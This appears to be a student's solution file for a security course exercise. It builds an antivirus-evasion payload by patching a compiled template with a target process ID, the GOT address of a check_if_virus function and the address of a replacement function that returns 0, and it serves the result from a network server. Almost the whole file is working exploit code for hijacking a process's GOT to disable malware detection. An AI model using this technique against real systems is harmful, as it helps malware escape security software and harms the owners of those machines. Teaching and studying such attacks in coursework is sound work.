import addresses
import evasion
import struct

class SolutionServer(evasion.EvadeAntivirusServer):

    def get_payload(self, pid: int) -> bytes:
        """Returns a payload to replace the GOT entry for check_if_virus.

        Reminder: We want to replace it with another function of a similar
        signature, that will return 0.

        Notes:
        1. You can assume we already compiled q3.c into q3.template.
        2. Use addresses.CHECK_IF_VIRUS_GOT, addresses.CHECK_IF_VIRUS_ALTERNATIVE
           (and addresses.address_to_bytes).

        Returns:
             The bytes of the payload.
        """
        PATH_TO_TEMPLATE = './q3.template'
        
        got_address = addresses.address_to_bytes(addresses.CHECK_IF_VIRUS_GOT)
        alternative_address = addresses.address_to_bytes(addresses.CHECK_IF_VIRUS_ALTERNATIVE) # check_if_live_patch() plt address
        
        
        with open(PATH_TO_TEMPLATE, 'rb') as f:
            payload = bytearray(f.read())
            
        offset_to_pid = payload.find(struct.pack("<I", 0x12345678))
        offset_to_address = payload.find(struct.pack("<I", 0x11223344))
        offset_to_data = payload.find(struct.pack("<I", 0x55667788))
        
        # Patch
        payload[offset_to_pid:offset_to_pid+4] = struct.pack('<I', pid)
        payload[offset_to_address:offset_to_address+4] = got_address
        payload[offset_to_data:offset_to_data+4] = alternative_address

        return bytes(payload)
        raise NotImplementedError()

    def print_handler(self, product: bytes):
        # WARNING: DON'T EDIT THIS FUNCTION!
        print(product.decode('latin-1'))

    def evade_antivirus(self, pid: int):
        # WARNING: DON'T EDIT THIS FUNCTION!
        self.add_payload(
            self.get_payload(pid),
            self.print_handler)


if __name__ == '__main__':
    SolutionServer().run_server(host='0.0.0.0', port=8000)
